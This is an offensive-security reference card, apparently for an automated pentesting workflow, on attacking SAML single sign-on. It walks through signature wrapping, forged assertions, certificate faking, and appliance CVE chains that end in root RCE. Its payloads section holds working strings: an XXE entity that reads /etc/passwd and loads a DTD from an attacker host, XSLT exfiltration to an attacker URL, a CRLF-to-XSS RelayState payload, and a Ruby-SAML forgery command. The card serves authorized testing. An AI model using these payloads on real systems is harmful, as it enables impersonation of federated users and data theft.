# SAML Attacks

`pentesting-web/saml-attacks/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/saml-attacks/README.md)

> Attacks against SAML SSO — signature wrapping/exclusion, canonicalization vs application text differentials, certificate faking, recipient confusion, XXE/XSLT, RelayState rXSS, and NetScaler/appliance memory-overread CVEs — enabling authentication bypass and impersonation of arbitrary federated users.

## Fire when you see (fingerprints)
- Login flow POSTs a `SAMLResponse` (and often `RelayState`) form field to an ACS/callback endpoint
- Base64 + deflate-encoded XML blobs in the auth flow (URL-decode → Base64 → raw inflate = XML)
- XML containing `samlp:Response`, `saml:Assertion`, `saml:NameID`, `ds:Signature`, `SubjectConfirmationData/@Recipient`, `AudienceRestriction`, `Conditions`
- SP/IdP endpoints: `/saml/login`, `/cgi/samlauth`, `/wsfed/passive`, `/oidauth/*`, `/cgi/logout`
- NetScaler/Citrix artifacts: `NSC_TASS`/`NSC_AAAC` cookies, `/logon/LogonPoint/tmindex.html`, `/vpn/js/rdx/core/rdx.js`, `Citrix-ns-orig-srcip` header
- Known vulnerable stacks: Ruby-SAML (GitLab SSO), xml-crypto, samlify, python3-saml, REXML<=3.2.4, goxmldsig, OpenSAML
- SP software exposing SAML even when SSO unconfigured (SolarWinds WHD, Synology DSM)


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm SAML surface — a `SAMLResponse` (±`RelayState`) POST to an ACS/callback, base64+deflate XML blobs, or SP/IdP endpoints (`/saml/login`, `/cgi/samlauth`, `/wsfed/passive`, `/oidauth/*`); fingerprint the stack (Ruby-SAML, xml-crypto, samlify, python3-saml, REXML≤3.2.4, OpenSAML; NetScaler `NSC_TASS`/`NSC_AAAC`) · *expect:* a capturable SAMLResponse that decodes URL→b64→inflate→XML · *→* pass: P1 · fail: class not present here, stop.
- [P0.2] two controlled federated accounts (attacker + victim, both yours) on the same IdP; SAML Raider loaded; proxy on; capture a valid signed baseline SAMLResponse.

**P1 · Surface mapping**
- [P1.1] enumerate SAML consumer endpoints (SAMLExtractor across in-scope subdomains); decode the baseline assertion and map the fields to mutate INDEPENDENTLY — Signature, NameID, Status, NotBefore/NotOnOrAfter, AudienceRestriction, Destination, Issuer, InResponseTo; also note AuthnRequest/AttributeQuery/LogoutRequest handlers.
- [P1.2] flag appliance exposure separately — NetScaler is per Gateway/AAA VIP + policy binding; an endpoint responding does NOT prove the vulnerable parser is reached.

**P2 · Detection probes**
- [P2.1] *do:* XML round-trip (parse→serialize→reparse, REXML) · *expect:* the first-child element changes (Y→Z) → parser-differential primitive present · *→* pass: P4 (XSW).
- [P2.2] *do:* signature-exclusion 3-way (valid signed vs corrupted `SignatureValue` vs ALL signatures removed) AND the verified-node 4-way diff (referenced node vs canonical bytes vs sig-lib verified node vs final app string for NameID) · *expect:* only the all-removed case still authenticates (fail-open branch), or the app consumes a different string than the sig verified · *→* pass: P3.
- [P2.3] *do:* fail-open — hit ACS with SSO disabled/never-configured/cert unset; submit a schema-valid UNSIGNED response; omit `Conditions` entirely; whitespace-only `<Issuer>` · *expect:* the unsigned/Conditions-less response is accepted or time checks skip · *→* pass: P3.
- [P2.4] *do:* NetScaler patch oracle — ONLY the validated fixed-length detectors (BishopFox CVE-2026-8452-check 575B/35B, CVE-2026-19490 `ctx=`+16 nulls=20 decoded, watchTowr CVE-2026-8451, valueless `?wctx`) · *expect:* the documented length/response delta · *→* pass: P5.4. floor: DO NOT sweep lengths — specific lengths crash nsppe/reboot via pitboss; fixed-length probes only, and only where the Gateway/AAA policy binds the parser.

**P3 · Confirmation**
- [P3.1] *do:* baseline (valid signed, your attacker NameID) vs one-changed-variable (the forged/mutated assertion) submitted to ACS with the SAME cookie jar + live CSRF token · *expect:* the SP authenticates the attacker-chosen Subject while signature validation still passes or is skipped — deterministic auth-state change · *→* pass: P4. floor: forge toward a KNOWN existing controlled account, not an auto-provisioned unknown (those yield authenticated-but-unusable sessions).

**P4 · Exploitation ladder**
- [P4.1] XSW #1–#8 in SAML Raider (Response-sig = XSW1-2; Assertion-sig = XSW3-8; XSW7/8 hide the evil Assertion in less-restrictive Extensions/Object to beat schema checks — see the XSW shape reference) · *expect:* the SP consumes the evil Subject while the signature still validates · floor: authenticate as your controlled victim only.
- [P4.2] signature stripping + certificate faking: remove ALL Signature elements (fail-open SP), or self-sign a clone cert (SAML Raider Save-and-Self-Sign) against a trust-not-validating SP · *expect:* forged assertion accepted · floor: controlled account.
- [P4.3] forged-assertion auth-as-arbitrary-user (one ceiling, three shapes): (a) text/comment/PI differential in NameID (`<?p ?>`/comment/CDATA/split-text, Payloads) so the sig verifies one identity while the app links another; (b) Ruby-SAML CVE-2024-45409 — patch IDs/NameID/Conditions + rewrite sig references/digests (Synacktiv PoC in Payloads); (c) end-to-end fail-open unsigned response (GET login to retain the cookie, parse the live form action + CSRF, build a schema-valid unsigned Response w/ Status=Success + attacker NameID, HTTP-POST with the same cookie jar) · *expect:* authenticated as the targeted existing federated user · floor: target your OWN victim NameID; one proof, stop.

**P5 · Escalation & chaining**
- [P5.1] XXE / XSLT (both run BEFORE signature verification — self-signed/invalid sig suffices): inject DOCTYPE/ENTITY `file:///etc/passwd` or an external DTD, or a `ds:Transform` XSLT `unparsed-text()` read/exfil (Payloads) · *expect:* file content in a reflected sink / exfil to your URL · floor: read ONE non-sensitive file (or canary exfil) and stop; the pre-auth XSLT transform-bomb / quadratic-canonicalization is MISSING-LIMIT-only — confirm at low volume, STOP at the trend, never degrade the target. Related: xxe, xslt-server-side-injection.
- [P5.2] RelayState rXSS + logout-param XSS: CRLF-inject the decoded RelayState to override `Content-Type: text/html` + `<svg/onload=…>` (Payloads), deliver via CSRF auto-POST; `oidauth…base=javascript:alert(123);` · *expect:* script executes in the SP origin · pivot → Related crlf-0d-0a.md.
- [P5.3] Token Recipient Confusion: hold a valid session at SP-Legit, intercept its SAMLResponse, replay to SP-Target sharing the same IdP · *expect:* access at SP-Target under the same account · floor: both SPs in scope + your account only.
- [P5.4] NetScaler CVE chain (appliance in scope): CVE-2026-19490 RelayState-length-as-disposition → anonymous Gateway session → (if `defaultAuthorizationAction=ALLOW`) clientless-VPN SSRF proxy → internal NITRO API → (mgmt creds) cron/file interface → root RCE; memory-overread CVEs → recover an active admin session cookie → replay · pivot: policy actually binds the vulnerable parser · floor: no length sweeps (P2.4); stop at first internal-reachability proof; persistent files (`/var/vpn/theme/x.php`) / NSPPE-* cores are the evidence, not reboot/uptime.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture the decoded baseline vs forged XML, the single mutated field, the signed-object-vs-consumed-object diff, before/after auth state, raw req/resp with cookie jar + CSRF, and HAR/screenshot. Run the 8-gate, independently re-verifying each SP check (Success + NotBefore/After + Audience=this SP + Destination=this ACS + Issuer=trusted + InResponseTo). Severity = demonstrated ceiling: forged-assertion/fail-open auth bypass = Critical (impersonate arbitrary federated user incl. DOMAIN\Administrator); rXSS = Medium/High; appliance SSRF→RCE = Critical — only for the chain actually landed.

**P7 · Write-back**
- record confirmed / refuted (sig layer + app consume the SAME node; trust validated; fail-closed on null cert) / blocked-by-control per technique + evidence ref to this card's results and engagement memory; note appliance exposure is per-VIP+policy and the NetScaler length-sweep is banned (reference-only) so it is never re-attempted.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a clean-context validator replays baseline (a valid signed assertion carrying the attacker's OWN NameID) vs the one-changed forged/wrapped/unsigned assertion against the same ACS with the same cookie jar + live CSRF, and observes the SP establish a session as the operator's OWN victim principal (NameID B) **while signature validation still passes or is skipped** — a cross-identity auth-state change, diffed vs the attacker-reads-own baseline, confirmed against a logged-out negative control (same POST, no session / no pending `AuthnRequest` → denied) and an independent re-check of each SP binding (Success + NotBefore/NotOnOrAfter + Audience=this SP + Destination=this ACS + Issuer=trusted + InResponseTo=pending). The signal is the session as B, never that the XML merely parsed.
- **Success shapes:** XSW#1–8 (Response-sig = #1–2, Assertion-sig = #3–8; #7/#8 hide the evil node in Extensions/Object to beat schema) — SP consumes the evil Subject while the sig verifies the original node; signature-exclusion fail-open (ALL sigs removed accepted while a corrupted `SignatureValue` is rejected — distinct from bad-sig rejection); certificate faking (self-signed clone accepted = trust not validated); canonicalization/text differential (`<?p ?>`/comment/CDATA/split-text in NameID → sig verifies `not-an-admin@…` while app consumes `admin@…`); Ruby-SAML CVE-2024-45409 (patched IDs/NameID/digests validate while SP consumes attacker fields); fail-open unsigned Response (schema-valid, Status=Success, attacker NameID); Token Recipient Confusion (assertion for SP-Legit accepted at SP-Target); whitespace-only `<Issuer>` / omitted `<Conditions>` accepted. Blind/appliance deltas: NetScaler CVE-2026-8452 (575B→`500 … 43549` vs 35B control), CVE-2026-19490 (`ctx=`+16 nulls = 20 decoded → HTTP 500 `43524` vs same-length `ctx=`+`A`*16 malformed-assertion control), CVE-2026-3055 (`?wctx` valueless → 302 with a leaking `NSC_TASS`). XXE/XSLT sub-rung = OOB external-entity callback or a benign file marker (`/etc/hostname`); RelayState rXSS = a benign DOM marker executes in the SP origin. A mechanism blocked on this target (e.g. one XSW variant beaten by schema) is NOT a negative for the others.
- **Benign proof (floor):** forge toward the operator's OWN existing victim NameID (never an auto-provisioned unknown — those yield authenticated-but-unusable sessions); one session as B = proof, then STOP; XXE/XSLT read ONE non-sensitive file or fire a canary OOB; rXSS = DOM marker, not `alert()`; NetScaler = validated fixed-length probes ONLY (no sweep — specific lengths crash nsppe/reboot via pitboss), stop at first internal-reachability proof; persistent files (`/var/vpn/theme/x.php`) / `NSPPE-*` cores are the evidence, not reboot/uptime; the pre-auth XSLT transform-bomb / quadratic-canonicalization DoS is MISSING-LIMIT-only — confirm at low volume, stop at the trend.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: forged-assertion / fail-open / XSW auth bypass = Critical (impersonate arbitrary federated user incl. `DOMAIN\Administrator`); appliance anonymous-session → clientless-VPN SSRF → credentialed root RCE = Critical only for the chain actually landed; a recovered admin-session memory-overread sample = High (cred-leak) scored at what was replayed; RelayState rXSS = Medium/High. Per-VIP policy binding and present trust material are precondition, not impact.
- **Fallback:** clean deterministic oracle (cross-identity session + logged-out control + re-verified SP bindings; OOB for the XXE/XSLT and appliance-reach sub-rungs). Where a comment-truncation identity-link is judged rather than mechanical, the LLM-judge sees ONLY raw PoC+response and is grounded in the per-role access map (three-way verdict), flagged judge-confirmed.

**Dedup:** collapse-by-root-cause · key = each distinct signature/assertion-validation flaw mechanism × the signed-message handler it lives on (login `Response`/ACS, `AuthnRequest`, `AttributeQuery`, `LogoutRequest`) — one validation flaw → one finding however many principals it forges; the RelayState-rXSS twin dedups per reflecting endpoint and the NetScaler CVEs per VIP+policy binding (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Collect & decode: capture SAMLResponse in SSO POST, URL decode → Base64 decode → raw inflate to raw XML
- SAMLExtractor: feed URL/URL-list to discover SAML consumer endpoints across subdomains
- XML round-trip test (parser differential): parse then serialize+reparse (e.g. REXML) and check if first child element changes
- Signature-exclusion 3-way compare: valid signed baseline vs corrupted SignatureValue vs ALL response+assertion signatures removed — only last succeeding = validator-branch bypass
- Verified-node differential: compare 4 outputs — referenced node, canonical bytes, sig library's verified node, final application string — for NameID/identity attributes
- Certificate faking via SAML Raider: self-sign a clone of the original cert and re-sign message/assertion
- Fail-open test: hit ACS while SSO disabled/never-configured/cert unset; omit `Conditions` entirely to skip time checks
- NetScaler CVE patch oracles (fixed-length probes ONLY, never sweep): BishopFox CVE-2026-8452-check (575B vs 35B control), CVE-2026-19490-check (ctx= + 16 null bytes = 20 decoded), watchTowr CVE-2026-8451, `/wsfed/passive?wctx` (no =) overread


## Exploitation
- XSW #1-#8: inject forged Response/Assertion elements that keep the signature valid but make application logic consume attacker nodes (enveloping/detached/Extensions-schema variants; XSW#7 abuses less-restrictive Extensions element vs OpenSAML)
- Canonicalization-vs-application text differential: insert processing instructions `<?p ?>`, comments `<!--x-->`, split text nodes, CDATA, mixed content into NameID so sig layer verifies one string while app consumes another → ATO on identity-linking
- Signed-error-response reuse: a genuinely signed error Response authorizing an assertion found elsewhere (require StatusCode=Success on the SAME verified response)
- Apply wrapping/verified-node tests to AuthnRequest, AttributeQuery, LogoutRequest — not just login responses (attribute disclosure / session termination)
- Ruby-SAML CVE-2024-45409: obtain ANY IdP-signed SAMLResponse, patch IDs/NameID/conditions + rewrite sig references/digests so validation passes while SP consumes attacker fields → auth as arbitrary user
- XML Signature Exclusion: remove ALL Signature elements; fail-open SP skips verification
- Certificate faking: sign with self-signed cert; SP that doesn't validate trust accepts it
- XXE: SAML responses are deflated+b64 XML — inject DOCTYPE/ENTITY (file:///etc/passwd, external DTD); `Reference URI`/`RetrievalMethod` can trigger external fetch if remote URI resolution permitted
- XSLT via SAML: transforms run BEFORE signature verification — self-signed/invalid sig suffices; `ds:Transform` XSLT reads files (unparsed-text) or exfils to attacker URL
- Token Recipient Confusion (SAML-TRC): valid session at SP-Legit, intercept its SAMLResponse, redirect to SP-Target sharing the same IdP → access under same account
- Fail-open SSO (unconfigured handler / null cert): submit schema-valid UNSIGNED SAMLResponse with Status=Success + attacker NameID → auth as existing federated user (SolarWinds CVE-2026-28323, Synology DS925+)
- RelayState rXSS: newline-inject CRLF into decoded RelayState, override `Content-Type: text/html`, inject `<svg/onload=alert(1)>`; deliver via CSRF auto-POST
- XSS in logout `base` param (Uber oidauth): `base=javascript:alert(123);`
- NetScaler memory overread CVEs: CVE-2026-3055 `/wsfed/passive?wctx` valueless-param leaks process memory in NSC_TASS; CVE-2026-8451/8452 PrefixList overread; CVE-2026-19490 RelayState-length-as-disposition → anonymous session → SSRF proxy
- Pre-auth XSLT transform bomb & quadratic canonicalization DoS (processing happens before auth)


## Escalation
- Signature bypass / forged assertion → authenticate as arbitrary existing user including DOMAIN\Administrator or user@domain directory identities
- NetScaler CVE-2026-19490 anonymous Gateway session → clientless-VPN SSRF proxy (if defaultAuthorizationAction=ALLOW) → reach internal NITRO API → with mgmt creds, cron: file interface → root RCE
- Memory overread → recover active admin session cookie → replay → authenticated appliance control
- Comment-truncation NameID differential → link attacker external identity to existing username/email → full ATO


## Bypasses
- XSW#7/#8 use less-restrictive schema elements (Extensions) to defeat schema-validation countermeasures (esp. OpenSAML)
- Missing-signature treated as 'nothing to verify' bypasses the validator branch (distinct from bad-signature rejection)
- XSLT/canonicalization run before signature verification → invalid/self-signed sig still processed
- Whitespace-only `<Issuer>` satisfies `issuer != null` then trims to '' matching empty configured issuer
- Omit `Conditions` entirely to skip time validation that only runs when Conditions present
- Valueless `?wctx` (no `=`) exercises different parser state than `?wctx=`
- RelayState base64 that decodes to CRLF header/body injection bypasses server-side decode


## Payloads
```
<saml:NameID><?p not-an-?>admin@example.com</saml:NameID>  (xml-crypto PI differential)
DOCTYPE foo [ <!ENTITY file SYSTEM "file:///etc/passwd"> <!ENTITY dtd SYSTEM "http://attacker/text.dtd"> ]  inside SAMLResponse
ds:Transform Algorithm=.../REC-xslt-19991116 with xsl:stylesheet unparsed-text('/etc/passwd') exfil to attacker URL
RelayState=DQpDb250ZW50LVR5cGU6IHRleHQvaHRtbA0KDQoNCjxzdmcvb25sb2FkPWFsZXJ0KDEpPg== (b64 of CRLF + Content-Type:text/html + <svg/onload=alert(1)>)
oidauth/prompt?base=javascript%3Aalert(123)%3B
GET /wsfed/passive?wctx HTTP/1.1  (valueless param memory overread)
python3 CVE-2024-45409.py -r response.url_base64 -n admin@example.com -o response_patched.url_base64
XSLT DoS: xsl:call-template name=d with n=27 → 2^27 nodes before sig rejection
ctx= + \x00*16 (20 decoded bytes) in RelayState for CVE-2026-19490 oracle
```


## Tools
- SAML Raider (Burp extension) — parse, apply XSW, Remove Signatures, Send Certificate to Certs, Save and Self-Sign, (Re-)Sign Message/Assertion, XSLT/XXE PoC
- SAMLExtractor — discover SAML consumer endpoints / mass-scan subdomains
- Synacktiv CVE-2024-45409.py PoC (`-r response -n admin@example.com -o patched`)
- BishopFox CVE-2026-8452-check (575B/35B oracle)
- BishopFox CVE-2026-19490-check
- watchTowr CVE-2026-8451 PoC
- NetScaler CLI triage: show authentication vserver/samlAction/samlIdPProfile, show ns version, show ns runningConfig | grep saml


## Notes
- A valid XML signature protects ONLY the signed object — SP must consume that exact object AND independently check Success status, NotBefore/NotOnOrAfter, AudienceRestriction=this SP, Destination=this ACS, Issuer=trusted IdP, InResponseTo=pending request. Mutate each independently.
- Test success AND error responses separately; a signed error Response must not authorize an assertion found elsewhere
- Missing trust material (cert null/empty/deleted) must fail CLOSED, never skip verification; look for `if mode in {response,assertion,both} verify(...)` with no rejecting else
- Forged NameID must survive post-parse account-resolution/canonical-name checks; prefer a known existing account over auto-provisioned unknown
- NetScaler exposure is per Gateway/AAA VIP + policy binding, not per appliance; an endpoint responding does NOT prove the vulnerable parser was reached
- DO NOT sweep probe lengths on production NetScaler — specific lengths crash nsppe/reboot via pitboss; use only the validated fixed-length detectors
- Appliance restart/uptime cannot distinguish failed vs successful exploit — persistent files (e.g. /var/vpn/theme/x.php) and NSPPE-* cores are stronger evidence
- Unterminated/unquoted SAML attribute overread: quoted values stop correctly but unquoted error-recovery only stops on space/>/NUL → over-reads later XML/heap into reflected sinks (cookies, logs, redirects)


## Diagrams to review (not in text)
- `../../images/image (1001).png` — Diagram of how REXML parsed the ORIGINAL XML document (first child = Y) — shows the tree the signature sees before round-trip; open to see exact node structure
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (1001).png
- `../../images/image (445).png` — Diagram of how REXML saw the SAME document AFTER parse+serialize round-trip (first child = Z) — visualizes the differential the text only summarizes numerically
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (445).png
- `../../images/image (506).png` — XSW #1 structure diagram — new root element wrapping the signature; open to see exact placement of evil Response/Assertion/Subject vs legitimate
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (506).png
- `../../images/image (466).png` — XSW #2 structure diagram — detached-signature variant node layout
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (466).png
- `../../images/image (120).png` — XSW #3 structure diagram — evil Assertion at same hierarchy level as original
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (120).png
- `../../images/image (551).png` — XSW #4 structure diagram — original Assertion nested as child of duplicated evil Assertion
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (551).png
- `../../images/image (1030).png` — XSW #5 structure diagram — copied Assertion envelopes the Signature (non-standard)
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (1030).png
- `../../images/image (169).png` — XSW #6 structure diagram — copied Assertion envelopes Signature which envelopes original Assertion (nested)
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (169).png
- `../../images/image (971).png` — XSW #7 structure diagram — copied Assertion inside an Extensions element to bypass schema validation
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (971).png
- `../../images/image (541).png` — XSW #8 structure diagram — original Assertion as child of a less-restrictive element (reverse of #7)
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (541).png


## Related
- pentesting-web/saml-attacks/saml-basics.md
- pentesting-web/xxe-xee-xml-external-entity.md (XML signature references Reference URI/RetrievalMethod)
- pentesting-web/xslt-server-side-injection
- pentesting-web/crlf-0d-0a.md
- network-services-pentesting enterprise VPN / NetScaler appliances



## Added from completeness review (2026-12-03)
_Primitives the adversarial card-vs-raw review found worth surfacing (the full page is in `knowledge/raw/`):_

- Unterminated/unquoted SAML attribute overread (CVE-2026-8451, watchTowr): the card keeps the CONCEPT in Notes but drops the concrete detection payloads from the raw — the malformed `AuthnRequest` that replaces the unquoted-attribute separator with newline/tab (AssertionConsumerServiceURL=11\nID=22) and the end-of-request unterminated-attribute shape, plus the request-length-shaping trick to move leaked bytes to a more useful heap position. A hunter working only from the card knows the bug exists but has no test string to reproduce it. Card Payloads should add the newline-separator malformed AuthnRequest and the trailing-unterminated-attribute payload.
- End-to-end forged-response ACS workflow for stateful SPs: raw gives an explicit procedure (GET login page to retain session cookie, parse live form action + CSRF token, build schema-valid unsigned Response, base64 for HTTP-POST binding, POST CSRF+SAMLResponse with same cookie jar, then verify on a protected resource) and warns that auto-provisioned unknown NameIDs yield authenticated-but-unusable sessions. Card compresses this to a single Notes line; the operational cookie-jar/CSRF-token requirement that makes a fail-open PoC actually land is weakened.


## XSW attack-shape reference (transcribed from the 8 flagged diagrams, read 2026-12-03)
_Signature-wrapping: place an attacker (evil) element so the VALIDATOR verifies the original signed node while the APPLICATION consumes the evil one. Response-signed = XSW1–2; Assertion-signed = XSW3–8. Test each with SAML Raider; success = SP authenticates the evil Subject while signature validation still passes._
- **XSW1** (Response sig): add an evil `Response` (ID=_evil) as the new root, wrapping the original signed `Response` (ID=_8c3b, `Reference URI=#_8c3b`); evil carries its own Assertion/Subject.
- **XSW2** (Response sig): as XSW1 but **detached** signature — `Reference`→ original `Response` ID=_8c3b, the `Signature` relocated as a sibling rather than enveloped.
- **XSW3** (Assertion sig): insert an evil `Assertion` (ID=_evil) as a sibling **above** the original signed `Assertion` (ID=_b615) at the same depth; processor takes the first (evil), validator verifies the original.
- **XSW4** (Assertion sig): as XSW3 but the original signed `Assertion` is nested as a **child** of the evil `Assertion`.
- **XSW5** (Assertion sig): evil `Assertion` copy; the original's `Signature` is moved so the **copied Assertion envelopes the Signature** (`Reference`→#_b615).
- **XSW6** (Assertion sig): evil `Assertion` envelopes the `Signature`, which in turn envelopes the original `Assertion` (deeper nesting of #_b615).
- **XSW7** (Assertion sig): add an `Extensions` element (less-restrictive schema) holding an evil `Assertion` with the **same ID** as the original — bypasses schema / ID-uniqueness checks.
- **XSW8** (Assertion sig): place the original signed `Assertion` inside an `Object` element within the `Signature` (another less-restrictive container).
